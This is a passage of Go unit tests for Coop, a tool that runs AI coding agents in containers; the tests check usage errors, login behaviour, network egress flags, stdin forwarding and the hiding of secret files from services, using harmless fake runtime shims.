				rt:    runtime.Runtime{Name: shim},
				rtSet: true,
			}
			if err := a.ensureACPImage(); err != nil {
				t.Fatalf("ensureACPImage = %v, want nil", err)
			}
			calls, _ := os.ReadFile(recorder)
			// Count INVOCATIONS, not the substring: one build line carries several --build-arg.
			builds := 0
			for _, line := range strings.Split(string(calls), "\n") {
				if strings.HasPrefix(line, "build ") {
					builds++
				}
			}
			if tc.wantBuild && builds == 0 {
				t.Errorf("a missing image must be built — ACP has no other way to recover:\n%s", calls)
			}
			if !tc.wantBuild && builds != 0 {
				t.Errorf("a present image must not trigger a build:\n%s", calls)
			}
			if builds > 1 {
				t.Errorf("built %d times, want at most 1 (the supervisor is the single-flight point):\n%s", builds, calls)
			}
		})
	}
}

// A dead daemon and a missing image both fail `image inspect`, and reporting the wrong one costs
// real debugging time: a Docker restart once filled an editor log with "run 'coop build'" while
// the image was present the whole time. requireLaunchImage must name the daemon when it is the cause.
func TestRequireLaunchImageBlamesTheDaemonNotTheImage(t *testing.T) {
	for _, tc := range []struct {
		name     string
		infoExit string
		want     string
	}{
		{"daemon unreachable", "1", "Docker is unavailable"},
		{"daemon up, image absent", "0", "not built"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			repo := t.TempDir()
			// Named "docker": EnsureDaemon probes only the Docker kind, which it reads off the binary.
			shim := filepath.Join(t.TempDir(), "docker")
			script := "#!/bin/sh\n" +
				"case \"$1\" in info) exit " + tc.infoExit + " ;; esac\n" +
				"case \"$1$2\" in imageinspect) exit 1 ;; esac\n" +
				"exit 0\n"
			if err := os.WriteFile(shim, []byte(script), 0o755); err != nil {
				t.Fatal(err)
			}
			a := &app{
				cfg:   &config.Config{BaseImage: "coop-box", ConfigDir: t.TempDir(), BoxHome: t.TempDir(), RepoOverride: repo},
				rt:    runtime.Runtime{Name: shim},
				rtSet: true,
			}
			_, img, err := a.resolveLaunchImage()
			if err == nil {
				err = a.requireLaunchImage(repo, img)
			}
			if err == nil {
				t.Fatal("launch image check succeeded with no image; want an error")
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Errorf("launch image check = %q, want it to mention %q", err, tc.want)
			}
		})
	}
}

// Sign-in needs no project: from a home folder that is a Git repository, which Coop refuses as a
// project, coop login still starts the provider's sign-in, and its box mounts no folder of the
// person's — the home folder least of all.
func TestLoginRunsFromAHomeFolderRepositoryWithoutMountingIt(t *testing.T) {
	home, _ := gitrepo.New(t)
	t.Setenv("HOME", home)
	t.Chdir(home)
	oldTTY := loginInputIsTerminal
	loginInputIsTerminal = func() bool { return true }
	defer func() { loginInputIsTerminal = oldTTY }()
	recorder := filepath.Join(t.TempDir(), "runtime-args")
	cfg := openNetwork(&config.Config{ConfigDir: filepath.Join(t.TempDir(), "coop"), BaseImage: "coop-box", BoxHome: t.TempDir(), Homes: true})
	a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
	var err error
	captureStderr(t, func() { _, err = a.loginTo("claude", config.DefaultProfile) })
	if err != nil && strings.Contains(err.Error(), "home folder") {
		t.Fatalf("login refused the home folder: %v", err)
	}
	data, _ := os.ReadFile(recorder)
	var run string
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "run ") {
			run = line
		}
	}
	if run == "" || !strings.HasSuffix(run, "claude auth login") {
		t.Fatalf("login did not start the provider's sign-in:\n%s", data)
	}
	resolved, err := filepath.EvalSymlinks(home)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(run, "source="+home) || strings.Contains(run, "source="+resolved) || strings.Contains(run, " -v "+home) || strings.Contains(run, " -v "+resolved) {
		t.Fatalf("the sign-in box mounts the home folder:\n%s", run)
	}
}

func TestResolveLaunchImageUsesTheBaseImageForLogin(t *testing.T) {
	repo := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, ".agent", "Dockerfile"), []byte("FROM scratch\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a := &app{
		cfg:           &config.Config{BaseImage: "coop-box", RepoOverride: repo},
		rt:            recordingRuntime(t, filepath.Join(t.TempDir(), "runtime-args")),
		rtSet:         true,
		loginProvider: "grok",
	}
	_, image, err := a.resolveLaunchImage()
	if err != nil {
		t.Fatal(err)
	}
	if image != "coop-box" {
		t.Fatalf("login image = %q, want the shared base image", image)
	}
}

func TestRepoCommandsRejectInvalidProjectBeforeRuntimeDetection(t *testing.T) {
	repo := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, project.File), []byte("box:\n  egres: none\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	marker := filepath.Join(t.TempDir(), "runtime-called")
	shim := filepath.Join(t.TempDir(), "runtime")
	if err := os.WriteFile(shim, []byte("#!/bin/sh\ntouch "+strconv.Quote(marker)+"\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	a := &app{cfg: &config.Config{RepoOverride: repo, RuntimeName: shim}}
	code, err := a.dispatch([]string{"run", "--", "true"})
	if code != -1 || err == nil || !strings.Contains(err.Error(), project.File) {
		t.Fatalf("dispatch = (%d, %v), want policy error", code, err)
	}
	if _, statErr := os.Stat(marker); !os.IsNotExist(statErr) {
		t.Fatalf("runtime detection ran before policy validation: %v", statErr)
	}
	a = &app{cfg: &config.Config{RepoOverride: repo, RuntimeName: shim}}
	code, err = a.cmdUpdate([]string{"--box-only"})
	if code != -1 || err == nil || !strings.Contains(err.Error(), project.File) {
		t.Fatalf("update --box-only = (%d, %v), want policy error", code, err)
	}
	if _, statErr := os.Stat(marker); !os.IsNotExist(statErr) {
		t.Fatalf("box update detected the runtime before policy validation: %v", statErr)
	}
}

// With no runtime that could run a child to hold it, an editor session on a broken project file ends on
// that file, before the supervisor starts anything.
func TestACPOuterRejectsInvalidProjectItCannotHoldBeforeSupervisor(t *testing.T) {
	repo := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, project.File), []byte("serve: [\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	called := false
	a := &app{
		cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()},
		acpSupervise: func([]string, *acpctl.Control) (int, error) {
			called = true
			return 0, nil
		},
	}
	code, err := a.cmdACP([]string{"codex"})
	if code != 1 || err == nil || !strings.Contains(err.Error(), project.File) {
		t.Fatalf("cmdACP = (%d, %v), want policy error", code, err)
	}
	if called {
		t.Fatal("ACP supervisor started before policy validation")
	}
}

// A preset named on the command line that no folder defines is rejected input (2); one that exists
// but does not load is a run that cannot start (1), like a settings file that does not parse. The
// same holds for coop loop, coop acp and coop <preset>, and none reaches the runtime.
func TestAPresetThatDoesNotLoadExitsByWhatWentWrong(t *testing.T) {
	repo := t.TempDir()
	if err := tasks.ScaffoldStateDirs(filepath.Join(repo, tasks.TasksRoot)); err != nil {
		t.Fatal(err)
	}
	broken := filepath.Join(repo, ".agent", "presets", "broken")
	if err := os.MkdirAll(broken, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(broken, "preset.yaml"), []byte("broken: true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	// acp resolves its runtime first, so it gets one that would fail the run if anything executed it.
	a := func() *app {
		return &app{cfg: &config.Config{ConfigDir: t.TempDir(), RepoOverride: repo},
			rt: runtime.Runtime{Name: "coop-must-not-execute"}, rtSet: true}
	}
	for _, c := range []struct {
		args []string
		want string
		code int
	}{
		{[]string{"loop", "missing"}, `Unknown agent or preset "missing" for "coop loop"`, 2},
		{[]string{"loop", "broken"}, `Could not load preset "broken"`, 1},
		{[]string{"acp", "broken"}, `Could not load preset "broken"`, 1},
		{[]string{"broken"}, `Could not load preset "broken"`, 1},
	} {
		code, err := a().dispatch(c.args)
		if code != c.code || err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("coop %s = (%d, %v); want exit %d with the preset's own error", strings.Join(c.args, " "), code, err, c.code)
		}
	}
	// A preset named by .agent/loop.yaml's work.agent was not typed, so its refusal says where it
	// came from, and a run that cannot start exits 1 even for a name nothing defines.
	if err := os.WriteFile(filepath.Join(repo, ".agent", "loop.yaml"), []byte("work:\n  agent: [fats]\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	code, err := a().dispatch([]string{"loop"})
	if want := `Could not use preset "fats" from .agent/loop.yaml's work.agent`; code != 1 || err == nil || !strings.Contains(err.Error(), want) {
		t.Errorf("coop loop with work.agent naming no preset = (%d, %v); want exit 1 saying %q", code, err, want)
	}
	// A review step's agent: takes presets too, so a word naming neither an agent nor a preset there
	// stops the run the same way, with the step named, before the runtime.
	if err := os.WriteFile(filepath.Join(repo, ".agent", "loop.yaml"), []byte("work:\n  agent: [claude]\nsignoff:\n  agent: [cluade]\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	code, err = a().dispatch([]string{"loop"})
	if want := `.agent/loop.yaml: signoff.agent: "cluade" is neither an agent`; code != 1 || err == nil || !strings.Contains(err.Error(), want) {
		t.Errorf("coop loop with signoff.agent naming nothing = (%d, %v); want exit 1 saying %q", code, err, want)
	}
}

// A bad flag or an unknown provider in the positional target is a usage error, and a malformed
// loop.yaml a run that cannot start; each reads as itself even where no container runtime is
// installed, since the runtime is looked up only once the run is otherwise valid.
func TestLoopReportsUsageBeforeRuntimeDiscovery(t *testing.T) {
	repo := t.TempDir()
	if err := tasks.ScaffoldStateDirs(filepath.Join(repo, tasks.TasksRoot)); err != nil {
		t.Fatal(err)
	}
	a := func() *app {
		return &app{cfg: &config.Config{RuntimeName: "coop-no-such-runtime-xyz", ConfigDir: t.TempDir(), RepoOverride: repo}}
	}
	oldTerminal := loopInputIsTerminal
	loopInputIsTerminal = func() bool { return false } // an agent's shell
	t.Cleanup(func() { loopInputIsTerminal = oldTerminal })
	for _, c := range []struct {
		args []string
		want string
	}{
		{[]string{"loop", "--max-tasks", "x"}, "Use a whole number greater than 0."},
		{[]string{"loop", "--max-tasks", "0"}, "Use a whole number greater than 0."},
		{[]string{"loop", "nope:target"}, `Unknown agent "nope:target"`},
		{[]string{"loop", "codex", "-d", "--debug-on-fail"}, `Cannot combine "--detach" and "--debug-on-fail"`},
		{[]string{"loop", "codex", "-d", "--reread-prompts"}, `Cannot combine "--detach" and "--reread-prompts"`},
		{[]string{"loop", "codex", "--reread-prompts"}, "coop loop --reread-prompts needs a person at a terminal"},
		{[]string{"loop", "stop", "now"}, `Unexpected argument "now"`},
		{[]string{"loop", "logs", "--tail"}, `--tail`},
		{[]string{"loop", "logs", "--task"}, `Missing value for "--task"`},
		{[]string{"loop", "logs", "--task", "nope"}, `No task "nope" in this project`},
	} {
		code, err := a().dispatch(c.args)
		if code != 2 || err == nil || !strings.Contains(err.Error(), c.want) || strings.Contains(err.Error(), "runtime") {
			t.Errorf("coop %s = (%d, %v); want a usage error (2) saying %q with no runtime lookup", strings.Join(c.args, " "), code, err, c.want)
		}
	}
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, ".agent", "loop.yaml"), []byte("work: [\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	// A committed loop.yaml that does not parse is a run that cannot start (1), not rejected input.
	if code, err := a().dispatch([]string{"loop", "codex"}); code != 1 || err == nil || !strings.Contains(err.Error(), "loop.yaml") || strings.Contains(err.Error(), "runtime") {
		t.Errorf("coop loop with a malformed loop.yaml = (%d, %v); want its parse error (1), no runtime lookup", code, err)
	}
	if err := os.Remove(filepath.Join(repo, ".agent", "loop.yaml")); err != nil {
		t.Fatal(err)
	}
	// Valid usage on a signed-in account still needs the runtime before any box work. The loop checks
	// the repository's own HEAD first, so this step runs in a repository with a commit.
	committed, _ := gitrepo.NewCommitted(t)
	if err := tasks.ScaffoldStateDirs(filepath.Join(committed, tasks.TasksRoot)); err != nil {
		t.Fatal(err)
	}
	signed := &app{cfg: &config.Config{RuntimeName: "coop-no-such-runtime-xyz", ConfigDir: t.TempDir(), RepoOverride: committed}}
	signInCred(t, signed.cfg, "codex", signed.cfg.DefaultProfileOf("codex"))
	if code, err := signed.dispatch([]string{"loop", "codex"}); code == 2 || err == nil || !strings.Contains(err.Error(), "runtime") {
		t.Errorf("coop loop codex with no runtime = (%d, %v); want the runtime error once usage is valid", code, err)
	}
	// A person at a terminal may give a pending review the prompts in .agent/loop.yaml.
	loopInputIsTerminal = func() bool { return true }
	if code, err := signed.dispatch([]string{"loop", "codex", "--reread-prompts"}); code == 2 || err == nil || !strings.Contains(err.Error(), "runtime") {
		t.Errorf("coop loop codex --reread-prompts at a terminal = (%d, %v); want the runtime error once usage is valid", code, err)
	}
}

// A stale/activity observation is not a workspace-wide refusal. The mount-launch barrier,
// held by actual boxes, owns the dangerous start window instead, and only that makes coop up wait.
func TestCmdUpAllowsAnIndependentStackBesideARecordedBox(t *testing.T) {
	repo := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, ".agent", "compose.yml"),
		[]byte("services:\n  db:\n    image: postgres:18\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	running, err := forkspace.BeginExecution(repo, forkspace.ExecutionSpec{Kind: forkspace.ExecutionLocalLoop, Workspace: repo})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = forkspace.EndExecution(repo, running) })
	a := &app{
		cfg:   &config.Config{RepoOverride: repo},
		rt:    composeUpRuntime(t, []string{"db"}, 0),
		rtSet: true,
	}
	var code int
	var runErr error
	out := captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
	if code != 0 || runErr != nil || strings.Contains(out, "Waiting for another") {
		t.Fatalf("cmdUp beside a recorded box = (%d, %v); want success with no wait\n%s", code, runErr, out)
	}
	if err := forkspace.EndExecution(repo, running); err != nil {
		t.Fatal(err)
	}
	out = captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
	if code != 0 || runErr != nil {
		t.Fatalf("cmdUp after the box ended = (%d, %v); want success\n%s", code, runErr, out)
	}
}

// Without a terminal, `coop up` cannot ask about a secret-looking bind: it starts the services with
// decoys and says which file is hidden and how to approve it. Once approved, it stays quiet.
func TestCmdUpWarnsAboutHiddenServiceSecretsWithoutATerminal(t *testing.T) {
	t.Setenv(box.ServiceStateRootEnv, t.TempDir())
	repo := t.TempDir()
	write := func(rel, body string) {
		t.Helper()
		p := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write("certs/tls.key", "-----BEGIN PRIVATE KEY-----\n")
	write(".agent/compose.yml", "services:\n  keycloak:\n    image: example/keycloak\n    volumes:\n      - \"../certs/tls.key:/certs/tls.key:ro\"\n")
	a := &app{cfg: &config.Config{RepoOverride: repo}, rt: composeShim{services: []string{"keycloak"}}.build(t), rtSet: true}
	var code int
	var runErr error
	out := captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
	if code != 0 || runErr != nil {
		t.Fatalf("cmdUp = (%d, %v), want the services to start with decoys; stderr:\n%s", code, runErr, out)
	}
	for _, want := range []string{"⚠ Secret files stay hidden from services", "  certs/tls.key", "To approve access, run coop up at a terminal."} {
		if !strings.Contains(out, want) {
			t.Errorf("cmdUp did not explain the hidden file (%q):\n%s", want, out)
		}
	}
	startReview, err := box.ReviewServiceStart(repo, filepath.Join(repo, ".agent", "compose.yml"), a.rt, true)
	if err != nil || startReview.Secrets == nil {
		t.Fatalf("review = %+v, err=%v", startReview, err)
	}
	if err := startReview.Secrets.Approve(); err != nil {
		t.Fatal(err)
	}
	out = captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
	if code != 0 || runErr != nil || strings.Contains(out, "empty files") {
		t.Fatalf("approved cmdUp = (%d, %v); stderr:\n%s", code, runErr, out)
	}
}

// `coop acp <agent> --egress filtered` is in the contract. The supervisor admits
// ONCE, and each child it spawns receives a reference to that one capture —
// never authority, and never its own admission.
func TestACPParsesTheNetworkFlagsAndAdmitsInTheSupervisor(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	repo := t.TempDir()
	cfg := &config.Config{
		ConfigDir: t.TempDir(), RepoOverride: repo, HomeInBox: "/home/node", BoxHome: t.TempDir(),
		BaseImage: "test-base", Homes: true, Egress: "open",
	}
	profileDir := cfg.AgentProfileDir("claude", "default")
	if err := os.MkdirAll(profileDir, 0o700); err != nil {
		t.Fatal(err)
	}
	credential := `{"claudeAiOauth":{"accessToken":"access","expiresAt":4102444800000,"scopes":["user:inference"]}}`
	if err := os.WriteFile(filepath.Join(profileDir, ".credentials.json"), []byte(credential), 0o600); err != nil {
		t.Fatal(err)
	}
	supervised := false
	a := &app{cfg: cfg, rt: recordingRuntime(t, filepath.Join(t.TempDir(), "runtime-args")), rtSet: true,
		acpSupervise: func([]string, *acpctl.Control) (int, error) { supervised = true; return 0, nil }}
	code, err := a.cmdACP([]string{"claude", "--egress", "filtered"})
	// This fixture's runtime is not Docker, so admission refuses at the runtime
	// preflight — which is the point: the flag reached admission instead of being
	// rejected as an argument, and no child was spawned.
	if err == nil || !strings.Contains(err.Error(), "filtered networking needs Docker or Apple Container") {
		t.Fatalf("acp --egress filtered = (%d, %v), want a network admission refusal", code, err)
	}
	if supervised {
		t.Fatal("the supervisor started before the network was admitted")
	}
	if a.network.Mode == nil || *a.network.Mode != egress.Filtered {
		t.Fatalf("the network flags were not parsed: %+v", a.network)
	}
	// An open ACP session admits nothing and holds no capture.
	a = &app{cfg: cfg, rt: a.rt, rtSet: true,
		acpSupervise: func([]string, *acpctl.Control) (int, error) { supervised = true; return 0, nil }}
	if code, err := a.cmdACP([]string{"claude", "--egress", "open"}); err != nil || code != 0 || !supervised {
		t.Fatalf("acp --egress open = (%d, %v), want the ordinary supervised session", code, err)
	}
	if a.acpCapture != nil {
		t.Fatal("an open ACP session captured a policy")
	}
	if value, err := acpChildCapture(a.acpCapture, "abc"); err != nil || value != "" {
		t.Fatalf("an open session handed a child %q (%v)", value, err)
	}
}

// The child's reference names the supervisor's snapshot and its own attempt, and
// an inherited one never rides in: this supervisor mints what its children get.
func TestACPChildCaptureIsAPerChildReference(t *testing.T) {
	a := &app{cfg: &config.Config{}, acpCapture: &box.CapturedEgress{
		Project: t.TempDir(), Fingerprint: strings.Repeat("a", 64), QualificationID: strings.Repeat("b", 64),
	}}
	first, err := acpChildCapture(a.acpCapture, "sup1")
	if err != nil {
		t.Fatal(err)
	}
	second, err := acpChildCapture(a.acpCapture, "sup1")
	if err != nil {
		t.Fatal(err)
	}
	if first == second {
		t.Fatal("two children shared one attempt identity")
	}
	for _, want := range []string{a.acpCapture.Project, a.acpCapture.Fingerprint, a.acpCapture.QualificationID, `"session_id":"acp-sup1"`} {
		if !strings.Contains(first, want) {
			t.Errorf("child capture %s is missing %q", first, want)
		}
	}
	cleaned := cleanACPChildEnv([]string{box.SessionNetworkCaptureEnv + "=inherited", acpAccountBindingsEnv + `={"antigravity":"other"}`, "PATH=/usr/bin"})
	if slices.ContainsFunc(cleaned, func(value string) bool { return strings.HasPrefix(value, box.SessionNetworkCaptureEnv+"=") }) {
		t.Fatalf("an inherited network capture reached the child: %v", cleaned)
	}
	if slices.ContainsFunc(cleaned, func(value string) bool { return strings.HasPrefix(value, acpAccountBindingsEnv+"=") }) {
		t.Fatalf("inherited ACP account bindings reached the child: %v", cleaned)
	}
}

// --readonly and --bare before `--` are unknown options in every launch command, refused before any
// runtime work. An agent launch hands the words it does not take to the agent, so there the refusal
// is what keeps coop's --bare from reaching Claude Code's own; past `--` the flag is the agent's.
func TestExposureFlagsAreUnknownOptions(t *testing.T) {
	lead := &preset.Preset{Name: "frontier", LeadTargets: []agents.Target{{Provider: "claude"}}}
	for name, tc := range map[string]struct {
		run  func(a *app) (int, error)
		want string
	}{
		"agent":    {func(a *app) (int, error) { return a.launchAgent("claude", []string{"--bare"}) }, `Unknown option "--bare" for "coop claude"`},
		"agent ro": {func(a *app) (int, error) { return a.launchAgent("claude", []string{"--readonly", "--", "x"}) }, `Unknown option "--readonly" for "coop claude"`},
		"preset":   {func(a *app) (int, error) { return a.launchPreset(lead, []string{"--readonly"}) }, `Unknown option "--readonly" for "coop frontier"`},
		"run":      {func(a *app) (int, error) { return a.cmdRun([]string{"--readonly", "--", "ls"}) }, `Unknown option "--readonly" for "coop run"`},
		"shell":    {func(a *app) (int, error) { return a.dispatch([]string{"shell", "--bare"}) }, `Unknown option "--bare" for "coop shell"`},
		"acp":      {func(a *app) (int, error) { return a.cmdACP([]string{"claude", "--bare"}) }, `Unknown option "--bare" for "coop acp"`},
		"fork acp": {func(a *app) (int, error) { return a.forkACP("myfork", []string{"claude", "--readonly"}) }, `Unknown option "--readonly" for "coop fork myfork acp"`},
	} {
		t.Run(name, func(t *testing.T) {
			recorder := filepath.Join(t.TempDir(), "runtime-args")
			a := &app{cfg: &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}, rt: recordingRuntime(t, recorder), rtSet: true}
			code, err := tc.run(a)
			if code != 2 || err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("= (%d, %v), want a usage refusal containing %q", code, err, tc.want)
			}
			if _, err := os.Stat(recorder); err == nil {
				t.Fatal("the runtime was invoked")
			}
		})
	}
	if err := refuseRemovedExposureFlags("coop claude", []string{"--", "--bare"}); err != nil {
		t.Fatalf("a flag past -- was refused instead of reaching the agent: %v", err)
	}
}

// `coop <agent> -p` with no prompt is a usage error before any runtime work, for every agent and a
// preset: an agent session never reads piped input, so the agent could only fail inside a box.
func TestPromptOptionWithNoPromptIsRefusedBeforeTheBox(t *testing.T) {
	lead := &preset.Preset{Name: "frontier", LeadTargets: []agents.Target{{Provider: "claude"}}}
	runs := map[string]func(a *app) (int, error){
		"frontier": func(a *app) (int, error) { return a.launchPreset(lead, []string{"-p"}) },
	}
	for _, name := range agents.Names() {
		runs[name] = func(a *app) (int, error) { return a.launchAgent(name, []string{"-p"}) }
		// A blank prompt is no prompt: `-p ""` started a box, and `-p "   "` made a model call.
		runs[name+" empty"] = func(a *app) (int, error) { return a.launchAgent(name, []string{"-p", ""}) }
		runs[name+" blank"] = func(a *app) (int, error) { return a.launchAgent(name, []string{"-p", "   "}) }
		runs[name+" -p=blank"] = func(a *app) (int, error) { return a.launchAgent(name, []string{"-p=  ", "--"}) }
	}
	runs["codex -p="] = func(a *app) (int, error) {
		return a.launchAgent("codex", []string{"--egress", "offline", "--search", "-p=", "--"})
	}
	for name, run := range runs {
		t.Run(name, func(t *testing.T) {
			recorder := filepath.Join(t.TempDir(), "runtime-args")
			a := &app{cfg: &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}, rt: recordingRuntime(t, recorder), rtSet: true}
			code, err := run(a)
			command := "coop " + strings.Fields(name)[0]
			if code != 2 || err == nil || !strings.Contains(err.Error(), `Missing value for "-p" in "`+command+`"`) ||
				!strings.Contains(err.Error(), command+` -p "fix the failing test"`) {
				t.Fatalf("= (%d, %v), want a usage refusal for -p", code, err)
			}
			if _, err := os.Stat(recorder); err == nil {
				t.Fatal("the runtime was invoked")
			}
		})
	}
	for _, args := range [][]string{{"-p", "go"}, {"-p", "-fix"}, {"-p=go"}, {"-p", "--", "--help"}, {"--", "-p"}, {"fix it", "-p"}, {"resume", "--last", "-p"}, {"fix it", "-p", ""}, {"-p", " go "}, {"-p", "", "--", "x"}} {
		if err := refuseEmptyPrompt("coop codex", args); err != nil {
			t.Errorf("refuseEmptyPrompt(%q) = %v, want the arguments left to the agent", args, err)
		}
	}
}

func TestCmdRunDelimiterForwardsLeadingOptions(t *testing.T) {
	for _, command := range []string{"--help", "--bare"} {
		t.Run(command, func(t *testing.T) {
			recorder := filepath.Join(t.TempDir(), "calls")
			cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(), BaseImage: "test-base", ImageOverride: "test-image"}
			cfg.SetEgress("none") // offline, as COOP_EGRESS=offline: this fake runtime has no gateway
			a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
			if code, err := a.cmdRun([]string{"--", command}); code != 0 || err != nil {
				t.Fatalf("run: %d %v", code, err)
			}
			raw, err := os.ReadFile(recorder)
			if err != nil || !strings.Contains(string(raw), " "+command+"\n") {
				t.Fatalf("command not forwarded: %s %v", raw, err)
			}
		})
	}
	a := &app{cfg: &config.Config{}}
	if code, err := a.cmdRun([]string{"--typo"}); code != 2 || err == nil {
		t.Fatalf("unknown option: %d %v", code, err)
	}
}

// Coop reads its options only before the command, as docker run does before its image: a command's
// own flags reach it unchanged even when Coop has an option by that name, and an option before the
// command still applies to the box.
func TestCmdRunStopsReadingOptionsAtTheCommand(t *testing.T) {
	offline := egress.None
	for _, tc := range []struct {
		args    []string
		command string       // what the box runs
		mode    *egress.Mode // the mode Coop took; nil leaves the default
	}{
		{[]string{"echo", "a", "--egress", "offline"}, "echo a --egress offline", nil},
		{[]string{"--egress", "offline", "echo", "a"}, "echo a", &offline},
		{[]string{"--egress=offline", "echo", "--egress", "open", "--allow-domain", "x.example", "--egress-rules", "r.yaml"},
			"echo --egress open --allow-domain x.example --egress-rules r.yaml", &offline},
		{[]string{"--egress", "offline", "--", "true"}, "true", &offline},
		{[]string{"--", "ls", "--help"}, "ls --help", nil},
		{[]string{"ls", "-h", "--readonly", "--bare"}, "ls -h --readonly --bare", nil},
	} {
		t.Run(strings.Join(tc.args, " "), func(t *testing.T) {
			recorder := filepath.Join(t.TempDir(), "calls")
			cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(), BaseImage: "test-base", ImageOverride: "test-image"}
			cfg.SetEgress("none") // offline, as COOP_EGRESS=offline: this fake runtime has no gateway
			a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
			if code, err := a.cmdRun(tc.args); code != 0 || err != nil {
				t.Fatalf("run: %d %v", code, err)
			}
			raw, err := os.ReadFile(recorder)
			if err != nil || !strings.Contains(string(raw), " test-image "+tc.command+"\n") {
				t.Errorf("the box did not run %q:\n%s %v", tc.command, raw, err)
			}
			if got := a.network.Mode; (got == nil) != (tc.mode == nil) || (got != nil && *got != *tc.mode) {
				t.Errorf("co:op took --egress %v, want %v", got, tc.mode)
			}
			if len(a.network.Domains) > 0 || a.network.RulesFile != "" {
				t.Errorf("co:op took the command's network options: %+v", a.network)
			}
		})
	}
}

// coop run and coop shell hand piped or redirected input to the command, which reads it as it would
// on the host: the box gets -i without a tty. /dev/null attaches nothing, and an agent session
// never reads stdin.
func TestRawCommandsReadPipedStdin(t *testing.T) {
	run := func(a *app) (int, error) { return a.cmdRun([]string{"--", "wc", "-l"}) }
	for _, tc := range []struct {
		name   string
		stdin  func(t *testing.T) *os.File
		launch func(a *app) (int, error)
		input  string // what the runtime client must receive; "" means stdin stays detached
	}{
		{"run from a pipe", pipedStdin("a\nb\n"), run, "a\nb\n"},
		{"run from a file", fileStdin("a\nb\n"), run, "a\nb\n"},
		{"run from dev null", nullStdin, run, ""},
		{"shell from a pipe", pipedStdin("echo hi; exit 7\n"), func(a *app) (int, error) { return a.dispatch([]string{"shell"}) }, "echo hi; exit 7\n"},
		{"agent session", pipedStdin("a\nb\n"), func(a *app) (int, error) { return a.runInBox([]string{"claude"}, "claude", nil) }, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			stdin := tc.stdin(t)
			saved := os.Stdin
			os.Stdin = stdin
			t.Cleanup(func() { os.Stdin = saved })
			dir := t.TempDir()
			calls, input := filepath.Join(dir, "calls"), filepath.Join(dir, "input")
			shim := filepath.Join(dir, "runtime")
			script := "#!/bin/sh\nprintf '%s\\n' \"$*\" >> " + strconv.Quote(calls) + "\n" +
				"if [ \"$1\" = run ]; then cat > " + strconv.Quote(input) + "; fi\n"
			if err := os.WriteFile(shim, []byte(script), 0o755); err != nil {
				t.Fatal(err)
			}
			cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(),
				BaseImage: "test-base", ImageOverride: "test-image", Shell: "bash"}
			cfg.SetEgress("none")
			a := &app{cfg: cfg, rt: runtime.Runtime{Name: shim}, rtSet: true}
			var code int
			var err error
			out := captureStderr(t, func() { code, err = tc.launch(a) })
			if code != 0 || err != nil {
				t.Fatalf("launch = (%d, %v)\n%s", code, err, out)
			}
			raw, err := os.ReadFile(calls)
			if err != nil {
				t.Fatal(err)
			}
			var argv []string
			for _, line := range strings.Split(string(raw), "\n") {
				if strings.HasPrefix(line, "run ") {
					if argv != nil {
						t.Fatalf("more than one box run:\n%s", raw)
					}
					argv = strings.Fields(line)
				}
			}
			got, err := os.ReadFile(input)
			if err != nil {
				t.Fatal(err)
			}
			if attached := slices.Contains(argv, "-i"); attached != (tc.input != "") || slices.Contains(argv, "-it") {
				t.Errorf("box stdin wiring: -i %v, want %v; argv %q", attached, tc.input != "", argv)
			}
			if string(got) != tc.input {
				t.Errorf("runtime client read %q, want %q", got, tc.input)
			}
		})
	}
}

// With COOP_HOMES=0 no account is connected, so a plain agent run that would reach its provider stops
// before its box starts, with the sign-in refusal. An offline one needs no sign-in and still starts.
func TestAgentRunWithoutHomesIsRefusedBeforeTheBox(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
